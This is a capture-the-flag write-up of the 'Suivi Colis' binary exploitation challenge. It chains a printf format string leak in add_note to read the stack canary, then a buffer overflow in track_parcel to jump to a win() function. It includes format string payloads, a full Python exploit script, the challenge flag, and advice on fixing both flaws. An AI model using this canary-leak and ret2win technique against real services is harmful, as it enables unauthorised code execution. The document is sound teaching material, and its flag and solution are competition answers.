---
title: "IPNET CYBER BATTLE 2026: Suivi Colis (Pwn)"
description: "A format string leak defeats a stack canary, then a buffer overflow redirects execution to a win function. A full ret2win write-up."
date: 2026-08-29 11:00:00 +0000
categories: [Writeups, IPNET CYBER BATTLE 2026]
hidden: true
tags: [ctf, ipnet-cyber-battle, pwn, buffer-overflow, format-string, canary, ret2win]
image:
  path: /assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-11.png
  alt: Disassembly of the track_parcel function
---

This is the binary exploitation challenge of the event. It combines two separate bugs in one program: a format string flaw and a buffer overflow. Taken alone, each one is partly contained; chained in the right order, they open a complete path to the flag.

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | IPNET CYBER BATTLE 2026 |
| **Category** | Pwn |
| **Flag** | `IPNET{frmt_str1ng_c0l1l0m3_tr4ck}` |
| **Connection** | `nc challenge.ipnetcyberbattle.net 4001` |
| **Challenge author** | p0w3r0ff |
| **Solved by** | **5KY11D01** |

---

## Challenge Description

> **ColiLome** runs a tracking terminal for its sorting centre agents: look up a parcel number, tour status, take notes. The service listens on the internal operations network.
>
> You are asked to check whether it leaks sensitive data.
>
> `nc challenge.ipnetcyberbattle.net 4001`
>
> Flag format: `IPNET{...}`. A file `suivis_colis.zip` is attached.

---

## Step 1: Reconnaissance of the Binary

First we unzip the attached file with `unzip`:

```bash
unzip suivis_colis.zip
```

![Unzipping the archive](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-01.png){: .shadow .rounded-10 }

We now have two files: `COLIS.md` and `suivi`. We read `COLIS.md` first, then identify the type of `suivi`.

```bash
cat COLIS.md
```

![The contents of COLIS.md](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-02.png){: .shadow .rounded-10 }

It describes the parcel number format: a `TG-228-` prefix, 7 digits, and a Luhn consistency check on the digits (example: `TG-228-1840291`). For now this is just information we note for later.

Then we use `file` to identify the type of `suivi`:

```bash
file suivi
```

![The file command on suivi](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-03.png){: .shadow .rounded-10 }

Breaking down each segment:

- **`ELF 64-bit LSB executable`**: an ELF executable (the standard Linux binary format, the equivalent of a Windows `.exe`), in 64 bits. **LSB** means least significant byte first, that is, little-endian.
- **`x86-64`**: the target CPU architecture. Registers are 64 bits, and a memory address is 8 bytes.
- **`dynamically linked`**: the binary does not contain all its functions itself; it uses shared libraries loaded at startup, such as `libc` (which provides `printf`, `fgets`, `fopen`). That is why we see `interpreter /lib64/ld-linux-x86-64.so.2` right after.
- **`not stripped`**: the symbols (function and variable names) are still present. We can list them directly instead of guessing what each block of code does.

The next question: does the program have security protections enabled (address randomisation, non-executable stack, stack overflow protection)? That needs a deeper look into the file structure.

## Step 2: Check the Binary's Security Protections

Before hunting for bugs, we need to know **which protections are active**, because that decides the whole exploitation strategy. We use the Python library `pyelftools`, which analyses and extracts information from ELF files.

We create a file `analyse.py`:

```python
from elftools.elf.elffile import ELFFile

with open("suivi", "rb") as f:
    elf = ELFFile(f)
    print("Type:", elf.header['e_type'])          # ET_EXEC = no PIE (fixed addresses)

    for seg in elf.iter_segments():
        if seg['p_type'] == 'PT_GNU_STACK':
            print("Executable stack:", bool(seg['p_flags'] & 0x1))   # NX?
        if seg['p_type'] == 'PT_GNU_RELRO':
            print("RELRO (at least partial)")

    symtab = elf.get_section_by_name('.symtab')
    for sym in symtab.iter_symbols():
        if 'stack_chk' in sym.name:
            print("Canary present:", sym.name)
        if sym['st_info']['type'] == 'STT_FUNC' and sym['st_value']:
            print(hex(sym['st_value']), sym['st_size'], sym.name)
```

What we want to observe: the binary type (PIE or not, which decides whether addresses are fixed or random), whether the stack is executable, whether a canary is present, and the full list of functions.

```bash
python analyse.py
```

![The output of analyse.py](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-04.png){: .shadow .rounded-10 }

### The binary's protections

```text
Type: ET_EXEC
Executable stack: False
RELRO (at least partial)
Canary present: __stack_chk_fail@GLIBC_2.4
```

- **`ET_EXEC`**: no PIE, fixed addresses on every run.
- **Executable stack: False**: NX is active, no shellcode on the stack.
- **Partial RELRO**: some protection on the dynamic function table (GOT), not critical for our approach.
- **Canary present**: we will have to deal with it. An overflow reaching the return address will cross it on the way.

A **canary** is an automatic protection against buffer overflows, inserted by the compiler. This already hints at a buffer overflow.

### The function list (sorted by address)

After removing the compiler-generated functions (which are not in the developer's source code), the ones that belong to the challenge are:

```text
0x4011f6  194  win
0x4012b8  311  luhn_ok
0x4013ef  259  track_parcel
0x4014f2  198  add_note
0x4015b8  141  menu
0x401645  224  main
```

Six developer functions. We already have intuitions about their roles, from `COLIS.md` and the names:

- `menu`: probably the options display at startup.
- `main`: the main loop that calls the others based on the user's choice.
- `luhn_ok`: the parcel number validation (the Luhn algorithm from `COLIS.md`).
- `track_parcel`: parcel tracking (probably reads a number from the user).
- `add_note`: adds a note (probably reads text from the user).
- `win`: a name that jumps out. In a PWN challenge, a function literally named "win" with no obvious link to the parcel-tracking logic is almost always **the final target to reach**, not a function meant to be called normally.

## Step 3: Disassemble the Interesting Functions

To confirm what each function does (rather than guessing from the name), we disassemble with the Python library `capstone`, which converts machine code into readable assembly. We start with `win`, since it is our final objective.

We create `disas.py`:

```python
from elftools.elf.elffile import ELFFile
from capstone import Cs, CS_ARCH_X86, CS_MODE_64

def disas(name, addr, size):
    with open("suivi", "rb") as f:
        elf = ELFFile(f)
        text = elf.get_section_by_name('.text')
        off = addr - text['sh_addr']
        code = text.data()[off:off+size]
    md = Cs(CS_ARCH_X86, CS_MODE_64)
    print(f"=== {name} ===")
    for insn in md.disasm(code, addr):
        print(f"{insn.address:#x}: {insn.mnemonic} {insn.op_str}")

disas("win", 0x4011f6, 194)
```

![The disassembly of win](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-05.png){: .shadow .rounded-10 }

Looking at the `call` instructions, these are calls to standard C library functions through the PLT. The addresses alone do not tell us which libc function is called, so we need to resolve them. We use `objdump`:

```bash
objdump -d suivi > full_disas.txt
grep -E "^0000000000401100|^0000000000401030|^00000000004010c0|^0000000000401080|^00000000004010e0|^0000000000401040|^0000000000401060" full_disas.txt
```

![Resolving the PLT addresses of win](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-06.png){: .shadow .rounded-10 }

We now see that `win` does `fopen -> fgets -> fputs -> fflush -> fclose`, exactly the classic C sequence for "open a file, read its contents, print it to the screen, then close it cleanly".

We know `win` opens a file and prints it, but not **which file**. The file name is a string stored elsewhere in the binary, referenced by a relative `rip + offset` address just before each `call`. We ask `objdump` to resolve the addresses around `win`:

```bash
objdump -d suivi | grep -A30 "<win>:"
```

![objdump around win](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-07.png){: .shadow .rounded-10 }

```text
401210: lea 0xdf1(%rip),%rax   # 402008 <_IO_stdin_used+0x8>
40121a: lea 0xde9(%rip),%rax   # 40200a <_IO_stdin_used+0xa>
401224: call fopen@plt
```

The two arguments of `fopen` point to `0x402008` and `0x40200a`, addresses in `.rodata` (read-only constants), where the program's literal strings live. We read the raw bytes there:

```bash
objdump -s -j .rodata suivi
```

![The .rodata dump](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-08.png){: .shadow .rounded-10 }

```text
402000: 01000200 00000000 72002f66 6c61672e   ........r./flag.
402010: 74787400 666c6167 20696e64 6973706f   txt.flag indispo
```

Decoding byte by byte, spotting the `\0` separators (`00` in hex = end of a C string):

- At `0x402008`: `"r"` then a `00` (`72 00` = `r\0`), the opening mode of `fopen`, `"r"` = read only. This is the second argument.
- At `0x40200a`: `"/flag.txt"` (`2f 66 6c 61 67 2e 74 78 74 00`), the file name, first argument.

**So the real call is `fopen("/flag.txt", "r")`.** `win` opens `/flag.txt` at the file system root, reads it with `fgets` and prints it with `fputs`.

Looking further in the dump, we also see other strings that confirm our understanding of the program, including one `IPNET{p4s_d4ns_l3_b1n}`, a flag hardcoded in the binary. It is quite telling: "p4s d4ns l3 b1n" reads as "not in the binary", so it is a fake flag (I tried it anyway, just in case).

Our final objective is confirmed: **make the program jump to `win()` instead of continuing its normal execution.** Next we need to find a function that reads user input and lets us overwrite the return address on the stack.

## Step 4: The Format String in add_note

The function most likely to handle user input is `add_note`. We disassemble it by changing the last line of `disas.py` to `disas("add_note", 0x4014f2, 198)`.

![The disassembly of add_note](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-09.png){: .shadow .rounded-10 }

There are two new PLT addresses we had not seen (`0x401090`, `0x401070`). We resolve them:

```bash
grep -E "401070|401090" full_disas.txt
```

![Resolving the new PLT addresses](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-10.png){: .shadow .rounded-10 }

```text
0x401070 -> printf     (new, and crucial)
0x401090 -> memset     (new)
```

Reading `add_note` with the complete table, there are **three calls to `printf`**. The third one (`0x40158b`) arrives right after the `fgets` that reads the user's input, which makes it the most suspicious:

```text
0x401583: lea rax, [rbp - 0x110]   ; address of the user buffer -> rax
0x401586: mov eax, 0
0x40158b: call printf
```

There is **no `mov rdi, rax`** that would set a `"%s"` format argument. The buffer containing the user's input becomes the **first argument of `printf`**, with no explicit `"%s"` format. That is exactly the signature of a **format string** flaw: `printf(buffer)` instead of `printf("%s", buffer)`.

The exploitable consequence: if we send input containing format specifiers (`%p`, `%x`, `%lx`), `printf` interprets them and **reads data from the stack**, which can reveal memory addresses, local values, and the **stack canary** we need to defeat.

## Step 5: The Buffer Overflow in track_parcel

Next we disassemble `track_parcel` to confirm there is a classic overflow in it, with `disas('track_parcel', 0x4013ef, 259)`.

![The disassembly of track_parcel](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-11.png){: .shadow .rounded-10 }

Analysing the flow:

1. The prologue (`sub rsp, 0x50`) reserves 80 bytes for local variables.
2. The canary is set up (`mov rax, qword ptr fs:[0x28]`, stored at `rbp - 8`).
3. The user read:

```text
lea rax, [rbp - 0x50]   ; buffer address, at the bottom of the reserved space
mov esi, 0x100          ; 256 bytes allowed
mov rdi, rax
call 0x4010c0           ; probably fgets(buf, 256, stdin)
```

The buffer only has **72 usable bytes** (80 reserved minus 8 for the canary), but the read accepts up to **256 bytes**. That gap is the flaw.

`track_parcel` contains a classic and exploitable **buffer overflow**: it reads up to 256 bytes into a space that only tolerates 72 before reaching sensitive stack data (canary, then saved RBP, then return address).

But we cannot exploit it directly yet, because there is a canary between the buffer and the return address. If we send more than 72 bytes without the exact canary value, the program detects the corruption and aborts before using our overwritten return address.

## Step 6: Compute the Overflow Offset

We formalise the stack layout from what we confirmed in `track_parcel`:

```text
sub rsp, 0x50              ; reserves 80 bytes (0x50)
lea rax, [rbp - 0x50]      ; buffer starts at rbp - 0x50
mov qword ptr [rbp - 8], rax   ; canary is stored at rbp - 8
```

Distance buffer to canary: `0x50 - 0x8 = 0x48 = 72 bytes`.

| Segment | Size | Position |
|:---|:---|:---|
| User buffer | 72 bytes | `rbp - 0x50` to `rbp - 0x08` |
| Canary | 8 bytes | `rbp - 0x08` to `rbp` |
| Saved RBP | 8 bytes | `rbp` to `rbp + 0x08` |
| Return address | 8 bytes | `rbp + 0x08` to `rbp + 0x10` |

The full payload:

```text
72 (buffer padding) + 8 (exact canary) + 8 (saved RBP padding) + 8 (address of win) = 96 bytes
```

The critical point: on those 96 bytes, we cannot put anything anywhere. The first 72 bytes and the 8 "RBP padding" bytes can be arbitrary (for example `A` and `B`). But the 8 canary bytes must be *exactly* this session's real canary value, otherwise the program detects the corruption and stops, and the last 8 bytes must be the address of `win` correctly encoded in little-endian.

## Step 7: Connect to the Service and Leak the Canary

First we see what the program looks like live on the remote server:

```bash
nc challenge.ipnetcyberbattle.net 4001
```

![The live menu over netcat](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-12.png){: .shadow .rounded-10 }

The menu confirms the mapping we guessed:

- **Option 1** -> `track_parcel` (our overflow target)
- **Option 2** -> `add_note` (our canary leak target)

Testing option 2 with a normal text echoes it back after "Enregistre: ", exactly what a `printf(buffer)` does with text that has no special characters. The difference only shows with `%p`, `%x`. So we reconnect, choose option 2, and send a format string payload:

```text
%1$p %2$p %3$p %4$p %5$p %6$p %7$p %8$p %9$p %10$p
```

![The format string leak](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-13.png){: .shadow .rounded-10 }

```text
Enregistre: 0x7ffcebab7c30 (nil) (nil) 0x1 (nil) 0x2432252070243125 ...
```

The format string flaw works. Position 1 looks like a stack address (`0x7ffc...`). Positions 6 onward are our own input string being read back (`0x25` = `%`, `0x31` = `1`, `0x24` = `$`, `0x70` = `p`). We have proof it works, but we have not scanned far enough to find the canary. We need a wider scan with a script. We ask for a helper `scan_canary.py`:

```python
import socket

def recv_all(s, timeout=1.5):
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

s = socket.create_connection(("challenge.ipnetcyberbattle.net", 4001), timeout=10)
print(recv_all(s).decode(errors="replace"))

s.sendall(b"2\n")
recv_all(s)

# narrowed scan: positions 30 to 50 only, shorter payload
payload = " ".join(f"{i}:%{i}$p" for i in range(30, 51)) + "\n"
print("Payload length:", len(payload))
s.sendall(payload.encode())

out = recv_all(s, timeout=2).decode(errors="replace")
print(out)

s.close()
```

![The output of scan_canary.py](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-14.png){: .shadow .rounded-10 }

Analysing position by position:

```text
30-37 : (nil)
38 : 0x7fff39d0ac70    <- stack address
39 : 0x81345cdbf1056900 <- canary candidate (ends in 00)
40 : 0x7fff39d0ac70    <- same stack address as position 38
41 : 0x4016eb          <- looks like a code address
43 : 0x402145          <- another plausible code address
45 : 0x81345cdbf1056900 <- SAME value as position 39
49 : 0x401645          <- code address
```

Three observations confirm each other:

1. **Position 39 = position 45**: the same value `0x81345cdbf1056900` appears twice, and it ends in `00`, exactly the canary signature (on Linux x86-64 the canary's least significant byte is a null byte).
2. **Position 41 = `0x4016eb`**: `main` starts at `0x401645` and is 224 bytes long, so it ends around `0x401725`. `0x4016eb` falls right in that range, so this is very likely the return address into `main`.
3. **Position 49 = `0x401645`**: exactly the start of `main` from `analyse.py`, which validates that our position mapping is reliable.

**The canary for this session is `0x81345cdbf1056900`, at position 39.**

One important caveat: this value is specific to this connection. If we reconnect, the canary will differ (it is generated once per process launch). So for the final exploit we must do the leak and the overflow in the **same TCP session**, without disconnecting in between.

## Step 8: Build the Final Exploit

We write a script (`final_exploit.py`) that, in a **single TCP connection**:

1. Connects and reads the menu.
2. Chooses option 2 (`add_note`) and sends `%39$016lx` to leak the canary in clean hexadecimal.
3. Converts that canary back to raw bytes (little-endian).
4. Chooses option 1 (`track_parcel`) and sends the overflow payload: 72 padding bytes + canary + 8 padding bytes (saved RBP) + address of `win`.

```python
import socket
import struct
import re

def recv_all(s, timeout=1.5):
    s.settimeout(timeout)
    data = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    except socket.timeout:
        pass
    return data

def solve():
    s = socket.create_connection(("challenge.ipnetcyberbattle.net", 4001), timeout=10)

    # read the menu
    recv_all(s)

    # 1) leak the canary via add_note (option 2)
    s.sendall(b"2\n")
    recv_all(s)
    s.sendall(b"%39$016lx\n")
    out = recv_all(s, timeout=2).decode(errors="replace")
    print("Raw response:", out)

    match = re.search(r"Enregistre:\s*([0-9a-f]{16})", out)
    if not match:
        print("Canary not found, aborting.")
        return

    canary = int(match.group(1), 16)
    print("Canary (value):", hex(canary))

    canary_bytes = struct.pack("<Q", canary)
    print("Canary (bytes):", canary_bytes)

    if 0x0a in canary_bytes:
        print("WARNING: the canary contains a newline byte, reconnect and retry.")
        return

    # 2) overflow + ret2win (option 1)
    WIN = 0x4011f6
    payload = b"A" * 72 + canary_bytes + b"B" * 8 + struct.pack("<Q", WIN) + b"\n"

    s.sendall(b"1\n")
    recv_all(s)
    s.sendall(payload)

    result = recv_all(s, timeout=3).decode(errors="replace")
    print("=== Final result ===")
    print(result)

    s.close()

solve()
```

![The final exploit result](/assets/img/posts/ipnet-cyber-battle-2026/suivi-colis-15.png){: .shadow .rounded-10 }

It was hard, but the flag is in hand:

```text
=== Final result ===
Numero invalide.
IPNET{frmt_str1ng_c0l1l0m3_tr4ck}
```

Recapping what just happened:

1. **The leaked canary** ends in `00`, exactly the expected signature. Confirmed.
2. **The payload sent to `track_parcel`**: 72 `A` + 8 exact canary bytes (repacked little-endian) + 8 `B` (saved RBP, irrelevant) + address of win (`0x4011f6`, little-endian). Because the canary matched the one generated for this session, the `__stack_chk_fail` check at the end of `track_parcel` passed without complaint.
3. **"Numero invalide."** is not an error: it is proof that execution followed the expected path. That message comes from the normal code of `track_parcel` (the `luhn_ok` validation rejecting `"AAAA..."`), but instead of returning normally to `main`, the overwritten return address redirected execution to `win()`, which opened `/flag.txt`, read it, and printed it.

```text
IPNET{frmt_str1ng_c0l1l0m3_tr4ck}
```

## In Summary: A Chain of Insufficient Defences

```text
Layer 1: non-stripped binary, visible symbols
    (names like "win" point the attacker straight at the objective)
Layer 2: stack canary present
    (active protection against directly overwriting the return address)
Layer 3: add_note() does printf(buffer) instead of printf("%s", buffer)
    (the real technical vulnerability: a format string that reads the stack at will)
Layer 4: track_parcel() does fgets(buf, 0x100, stdin) into a 72-byte buffer
    (a classic buffer overflow, but not enough on its own because of the canary)
Result: the format string neutralises the overflow's protection -> ret2win to win() -> read /flag.txt
```

Each layer, taken alone, is a classic and real bad practice found in real C code, not only in CTFs:

- **`printf(buffer)` instead of `printf("%s", buffer)`** is an extremely common mistake when a developer just wants to "print what the user typed". It is a real vulnerability class (CWE-134) behind real historical CVEs (for example in wu-ftpd, and more recently in embedded firmware).
- **The stack canary**, enabled by default on most modern compilations (`gcc` with `fstack-protector`), is a good hardening practice; but it protects against one precise scenario (overwriting the return address blindly). It does not protect against an information leak that reveals its exact value beforehand.
- **A non-stripped binary** makes reconnaissance much easier, but it is not the root cause: even stripped, the same chain (leak plus overflow) stays possible, just longer to set up.

### The Most Important Point

The canary protection relies entirely on the assumption that **its value stays secret from the attacker**. Once that assumption falls (the format string in `add_note`), the canary stops being an unbreakable wall and becomes a simple value to copy correctly into the payload. That is the danger of having **two distinct bugs in the same program**: alone, each is partly contained (the format string only reads memory, the overflow is blocked by the canary), but combined in the right order, they cancel each other out and open a complete exploitation path.

### How to Prevent It

If only one bug had to be fixed in absolute priority, it would be the **format string in `add_note`**: it is what turns an effective protection (the canary) into a bypassable obstacle, by letting any stack data be read at will.

The critical flaw is the `printf(buffer)` call in `add_note`, which treats user input as a format string instead of plain data to display. Always write `printf("%s", buffer)` (or `puts(buffer)` if no formatting is needed), and more broadly enable the compiler warnings that detect this pattern automatically (`-Wformat -Wformat-security` under `gcc`, even `-Werror` to block compilation). In parallel, fix the buffer overflow in `track_parcel` by aligning the size read by `fgets` with the real buffer size (`fgets(buf, sizeof(buf), stdin)` rather than a hardcoded constant like `0x100`), the most frequent cause of overflows in C. Finally, it is recommended to compile production binaries stripped (`strip` or `-s` at link time) so as not to ease reconnaissance, and to enable PIE on top of the canary and NX, so that even an overflow cannot target a fixed address like `win()` without an additional address leak.

Challenge solved by **5KY11D01**.
